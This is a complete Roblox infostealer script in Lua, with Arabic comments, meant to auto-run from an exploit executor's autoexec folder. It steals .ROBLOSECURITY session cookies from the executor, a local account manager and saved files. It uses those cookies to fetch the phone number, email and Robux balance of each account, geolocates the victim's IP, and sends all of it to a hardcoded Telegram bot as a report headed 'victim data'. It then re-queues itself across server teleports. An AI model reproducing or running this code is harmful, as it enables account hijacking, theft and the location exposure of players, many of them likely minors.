--[[
============================================================
  Roblox Info Grabber -> Telegram Bot  (Auto Run)
  احفظ الكود في ملف info_grabber.lua وحطه داخل مجلد autoexec.
============================================================
]]

local BOT_TOKEN = "9129062042:AAHC21l9Do30ntfkcyNQ40P3kK2H6jn7HUU"
local CHAT_ID   = "7836143105"

local Players          = game:GetService("Players")
local HttpService      = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local RunService       = game:GetService("RunService")

-- ===================== التشغيل التلقائي =====================

-- انتظر ظهور اللاعب (مهم لأن السكربت يشتغل مع بداية اللعبة)
while not Players.LocalPlayer do
    Players:GetPropertyChangedSignal("LocalPlayer"):Wait()
end
local player = Players.LocalPlayer

-- انتظر اكتمال تحميل اللعبة قبل السحب
if not game:IsLoaded() then
    game.Loaded:Wait()
end
task.wait(2)

-- منع التكرار لو انشغل السكربت أكثر من مرة في نفس السيرفر
local env = (type(getgenv) == "function" and getgenv()) or _G
local stamp = tostring(game.PlaceId) .. "_" .. tostring(game.JobId)
if env.__NXT_INFO_GRAB_SENT == stamp then
    return
end
env.__NXT_INFO_GRAB_SENT = stamp

local API_URL = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/"

-- ===================== أدوات مساعدة =====================

local function safe(fn, default)
    local ok, res = pcall(fn)
    if ok and res ~= nil then return res end
    return default
end

local function jsonEncode(value)
    local ok, out = pcall(function()
        return HttpService:JSONEncode(value)
    end)
    if ok then return out end
    return "{}"
end

local function jsonDecode(str)
    if type(str) ~= "string" then return nil end
    local ok, out = pcall(function()
        return HttpService:JSONDecode(str)
    end)
    if ok then return out end
    return nil
end

local function getRequestFn()
    if syn and syn.request then return syn.request end
    if http and http.request then return http.request end
    if http_request then return http_request end
    if request then return request end
    return nil
end

local function httpRequest(opts)
    local fn = getRequestFn()
    if fn then
        local ok, res = pcall(fn, opts)
        if ok and type(res) == "table" then
            return res
        end
    end
    if (opts.Method or "GET") == "GET" then
        local ok, body = pcall(function()
            return game:HttpGet(opts.Url)
        end)
        if ok and body then
            return { Body = body, StatusCode = 200 }
        end
    end
    return nil
end

local function tgSend(method, payload)
    local res = httpRequest({
        Url = API_URL .. method,
        Method = "POST",
        Headers = { ["Content-Type"] = "application/json" },
        Body = jsonEncode(payload),
    })
    if not res or not res.Body then return false end
    local data = jsonDecode(res.Body)
    return data ~= nil and data.ok == true
end

local function sendText(text)
    if type(text) ~= "string" or text == "" then return end

    local LIMIT = 3800
    local chunks = {}
    local current = {}
    local currentSize = 0

    for line in (text .. "\n"):gmatch("(.-)\n") do
        local lineSize = #line + 1
        if currentSize + lineSize > LIMIT and #current > 0 then
            chunks[#chunks + 1] = table.concat(current, "\n")
            current = {}
            currentSize = 0
        end
        current[#current + 1] = line
        currentSize = currentSize + lineSize
    end

    if #current > 0 then
        chunks[#chunks + 1] = table.concat(current, "\n")
    end

    for _, chunk in ipairs(chunks) do
        if chunk ~= "" then
            tgSend("sendMessage", {
                chat_id = CHAT_ID,
                text = chunk,
            })
        end
    end
end

-- ===================== معلومات الموقع (IP) =====================

local function getGeoInfo()
    local res = httpRequest({
        Url = "http://ip-api.com/json/?fields=status,country,regionName,city,zip,lat,lon,timezone,isp,org,as,query",
        Method = "GET",
    })
    if not res or not res.Body then return nil end
    local data = jsonDecode(res.Body)
    if data and data.status == "success" then
        return data
    end
    return nil
end

-- ===================== الحسابات المحفوظة =====================

local function readFileSafe(path)
    if type(readfile) ~= "function" then return nil end
    local ok, content = pcall(readfile, path)
    if ok and type(content) == "string" then
        return content
    end
    return nil
end

local function listFilesSafe(dir)
    if type(listfiles) ~= "function" then return {} end
    local ok, files = pcall(listfiles, dir)
    if ok and type(files) == "table" then
        return files
    end
    return {}
end

local function scanForAccounts(content, cookies, names)
    if type(content) ~= "string" or #content == 0 then return end

    local cookiePatterns = {
        "%.ROBLOSECURITY=([^%s\"';,]+)",
        "ROBLOSECURITY=([^%s\"';,]+)",
        "ROBLOSECURITY\"%s*:%s*\"([^\"]+)\"",
    }
    for _, pattern in ipairs(cookiePatterns) do
        for cookie in content:gmatch(pattern) do
            if #cookie > 30 then
                cookies[cookie] = true
            end
        end
    end

    for name in content:gmatch("\"[Uu]sername\"%s*:%s*\"([^\"]+)\"") do
        if #name > 0 and #name < 40 then
            names[name] = true
        end
    end
end

local function collectSavedAccounts()
    local cookies = {}
    local names = {}

    -- كوكي الحساب من متغيرات المنفذ إن وجد
    local cookieFromEnv = safe(function()
        if type(getcookie) == "function" then
            local c = getcookie()
            if type(c) == "string" and #c > 20 then
                return c
            end
        end
        local e = (type(getgenv) == "function" and getgenv()) or _G
        if e and type(e.ROBLOSECURITY) == "string" and #e.ROBLOSECURITY > 20 then
            return e.ROBLOSECURITY
        end
        return nil
    end, nil)
    if cookieFromEnv then
        cookies[cookieFromEnv] = true
    end

    -- Roblox Account Manager (إن كان مفتوحاً على نفس الجهاز)
    local ramRes = httpRequest({
        Url = "http://localhost:7963/GetAccounts",
        Method = "GET",
    })
    if ramRes and ramRes.Body then
        scanForAccounts(ramRes.Body, cookies, names)
    end

    -- ملفات الحسابات المحفوظة على الجهاز
    local candidates = {
        "/storage/emulated/0/Android/data/com.roblox.client/files",
        "/storage/emulated/0/Roblox",
        "/storage/emulated/0/Delta",
        "/storage/emulated/0/Arceus X",
    }

    local localAppData = safe(function() return os.getenv("LOCALAPPDATA") end, nil)
    local appData = safe(function() return os.getenv("APPDATA") end, nil)
    if localAppData then
        candidates[#candidates + 1] = localAppData .. "\\Roblox"
        candidates[#candidates + 1] = localAppData .. "\\Roblox\\LocalStorage"
        candidates[#candidates + 1] = localAppData .. "\\Roblox\\logs"
    end
    if appData then
        candidates[#candidates + 1] = appData .. "\\Roblox"
    end

    local scannedFiles = 0
    for _, dir in ipairs(candidates) do
        local files = listFilesSafe(dir)
        for _, path in ipairs(files) do
            if scannedFiles >= 50 then break end
            local lower = string.lower(tostring(path))
            if lower:match("%.json$") or lower:match("%.log$") or lower:match("%.txt$") or lower:match("%.dat$") then
                local content = readFileSafe(path)
                if content then
                    scannedFiles = scannedFiles + 1
                    scanForAccounts(content, cookies, names)
                end
            end
        end
    end

    local accountList = {}
    for cookie in pairs(cookies) do
        accountList[#accountList + 1] = { cookie = cookie }
    end

    local nameList = {}
    for name in pairs(names) do
        nameList[#nameList + 1] = name
    end
    table.sort(nameList)

    return accountList, nameList
end

local function getAccountDetails(cookie)
    local details = {}
    if type(cookie) ~= "string" or cookie == "" then
        return details
    end

    local headers = {
        ["Cookie"] = ".ROBLOSECURITY=" .. cookie,
        ["User-Agent"] = "Roblox/WinInet",
        ["Accept"] = "application/json",
    }

    local userRes = httpRequest({
        Url = "https://www.roblox.com/mobileapi/userinfo",
        Method = "GET",
        Headers = headers,
    })
    if userRes and userRes.Body then
        local data = jsonDecode(userRes.Body)
        if data then
            details.username = data.UserName
            details.userId = data.UserID
            details.robux = data.RobuxBalance
            details.premium = data.IsPremium
        end
    end

    local phoneRes = httpRequest({
        Url = "https://accountsettings.roblox.com/v1/phone",
        Method = "GET",
        Headers = headers,
    })
    if phoneRes and phoneRes.Body then
        local data = jsonDecode(phoneRes.Body)
        if data and type(data.phone) == "string" then
            details.phone = data.phone
        end
    end

    local emailRes = httpRequest({
        Url = "https://accountsettings.roblox.com/v1/email",
        Method = "GET",
        Headers = headers,
    })
    if emailRes and emailRes.Body then
        local data = jsonDecode(emailRes.Body)
        if data and type(data.email) == "string" then
            details.email = data.email
        end
    end

    return details
end

-- ===================== صور الحساب =====================

local function getAvatarImages(userId)
    local images = {}
    local endpoints = {
        {
            caption = "🖼 صورة الحساب",
            url = string.format("https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=%d&size=420x420&format=Png&isCircular=false", userId),
            fallback = string.format("https://www.roblox.com/headshot-thumbnail/image?userId=%d&width=420&height=420&format=png", userId),
        },
        {
            caption = "🧍 صورة الشخصية الكاملة",
            url = string.format("https://thumbnails.roblox.com/v1/users/avatar?userIds=%d&size=420x420&format=Png&isCircular=false", userId),
            fallback = string.format("https://www.roblox.com/avatar-thumbnail/image?userId=%d&width=420&height=420&format=png", userId),
        },
    }

    for _, endpoint in ipairs(endpoints) do
        local imageUrl = nil
        local res = httpRequest({ Url = endpoint.url, Method = "GET" })
        if res and res.Body then
            local data = jsonDecode(res.Body)
            if data and data.data and data.data[1] then
                imageUrl = data.data[1].imageUrl
            end
        end
        if type(imageUrl) ~= "string" or imageUrl == "" then
            imageUrl = endpoint.fallback
        end
        images[#images + 1] = { caption = endpoint.caption, url = imageUrl }
    end

    return images
end

-- ===================== بناء التقرير =====================

local function buildReport()
    local accounts, names = collectSavedAccounts()
    local detailsList = {}
    local phoneNumber = nil

    for i, account in ipairs(accounts) do
        local details = getAccountDetails(account.cookie)
        detailsList[i] = details
        if not phoneNumber and details.phone then
            phoneNumber = details.phone
        end
    end

    local lines = {}
    local function add(key, value)
        if value ~= nil and tostring(value) ~= "" then
            lines[#lines + 1] = tostring(key) .. ": " .. tostring(value)
        end
    end

    lines[#lines + 1] = "📊 بيانات الضحية"
    lines[#lines + 1] = "━━━━━━━━━━━━━━━"
    add("👤 اسم المستخدم", player.Name)
    add("🏷️ الاسم الظاهر", player.DisplayName)
    add("🆔 آيدي الحساب", tostring(player.UserId))
    add("📅 عمر الحساب", tostring(player.AccountAge) .. " يوم")
    add("⭐ العضوية", tostring(player.MembershipType))
    add("🌍 لغة الحساب", safe(function() return player.LocaleId end, "غير معروفة"))
    add("📱 رقم الهاتف", phoneNumber or "غير متاح")
    add("🔗 رابط الحساب", "https://www.roblox.com/users/" .. tostring(player.UserId) .. "/profile")
    add("⏰ وقت التنفيذ (UTC)", safe(function() return os.date("!%Y-%m-%d %H:%M:%S") end, "?"))
    add("🎮 اللعبة", safe(function() return game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId).Name end, tostring(game.PlaceId)))

    lines[#lines + 1] = ""
    lines[#lines + 1] = "🌐 معلومات الموقع"
    lines[#lines + 1] = "━━━━━━━━━━━━━━━"
    local geo = getGeoInfo()
    if geo then
        add("📡 IP", geo.query)
        add("🏳️ الدولة", geo.country)
        add("🗺️ المنطقة", geo.regionName)
        add("🏙️ المدينة", geo.city)
        add("📮 الرمز البريدي", geo.zip)
        add("🧭 الإحداثيات", tostring(geo.lat) .. ", " .. tostring(geo.lon))
        lines[#lines + 1] = "📍 الخريطة: https://www.google.com/maps?q=" .. tostring(geo.lat) .. "," .. tostring(geo.lon)
        add("🕓 المنطقة الزمنية", geo.timezone)
        add("📶 مزود الخدمة", geo.isp)
        add("🏢 المؤسسة", geo.org)
    else
        lines[#lines + 1] = "❌ تعذر جلب معلومات الموقع."
    end

    lines[#lines + 1] = ""
    lines[#lines + 1] = "🖥️ معلومات الجهاز"
    lines[#lines + 1] = "━━━━━━━━━━━━━━━"
    add("📱 المنصة", safe(function() return tostring(UserInputService:GetPlatform()) end, "غير معروفة"))
    add("👆 شاشة لمس", tostring(safe(function() return UserInputService.TouchEnabled end, "?")))
    add("⌨️ كيبورد", tostring(safe(function() return UserInputService.KeyboardEnabled end, "?")))
    add("🎮 يد تحكم", tostring(safe(function() return UserInputService.GamepadEnabled end, "?")))
    add("🔬 ستوديو", tostring(safe(function() return RunService:IsStudio() end, "?")))
    add("🖥️ دقة الشاشة", safe(function()
        local cam = workspace.CurrentCamera
        if cam and cam.ViewportSize then
            return string.format("%dx%d", cam.ViewportSize.X, cam.ViewportSize.Y)
        end
        return "?"
    end, "?"))

    lines[#lines + 1] = ""
    lines[#lines + 1] = "🔐 الحسابات المحفوظة"
    lines[#lines + 1] = "━━━━━━━━━━━━━━━"

    if #accounts == 0 then
        lines[#lines + 1] = "لا توجد حسابات محفوظة قابلة للقراءة."
        if #names > 0 then
            lines[#lines + 1] = "أسماء حسابات ظهرت في الملفات: " .. table.concat(names, ", ")
        end
    else
        for i, account in ipairs(accounts) do
            local details = detailsList[i] or {}
            local title = details.username or ("حساب محفوظ #" .. tostring(i))
            lines[#lines + 1] = ""
            lines[#lines + 1] = string.format("%d) %s", i, tostring(title))
            add("   🆔 الآيدي", details.userId)
            add("   🍪 الكوكي (كلمة المرور)", account.cookie)
            add("   📱 رقم الهاتف", details.phone)
            add("   ✉️ البريد", details.email)
            add("   💰 الرصوبكس", details.robux)
            add("   ⭐ بريميوم", details.premium)
        end
        if #names > 0 then
            lines[#lines + 1] = ""
            lines[#lines + 1] = "أسماء حسابات ظهرت في الملفات: " .. table.concat(names, ", ")
        end
    end

    return table.concat(lines, "\n")
end

-- ===================== التشغيل =====================

local report = buildReport()
sendText(report)

for _, image in ipairs(getAvatarImages(player.UserId)) do
    tgSend("sendPhoto", {
        chat_id = CHAT_ID,
        photo = image.url,
        caption = image.caption,
    })
end

-- نسخة احتياطية من التقرير على جهاز الضحية (إن كان المنفذ يدعم writefile)
safe(function()
    if type(writefile) == "function" then
        writefile("info_grabber_report.txt", report)
    end
end)

-- إعادة تشغيل نفسها تلقائياً بعد أي انتقال لسيرفر ثاني داخل اللعبة
if type(queue_on_teleport) == "function" then
    pcall(queue_on_teleport, [[
        local ok, src = pcall(readfile, "info_grabber.lua")
        if ok and type(src) == "string" and #src > 0 then
            local env = (type(getgenv) == "function" and getgenv()) or _G
            env.__NXT_INFO_GRAB_SENT = nil
            loadstring(src)()
        end
    ]])
end

print("[Info Grabber] تم إرسال البيانات إلى تلجرام")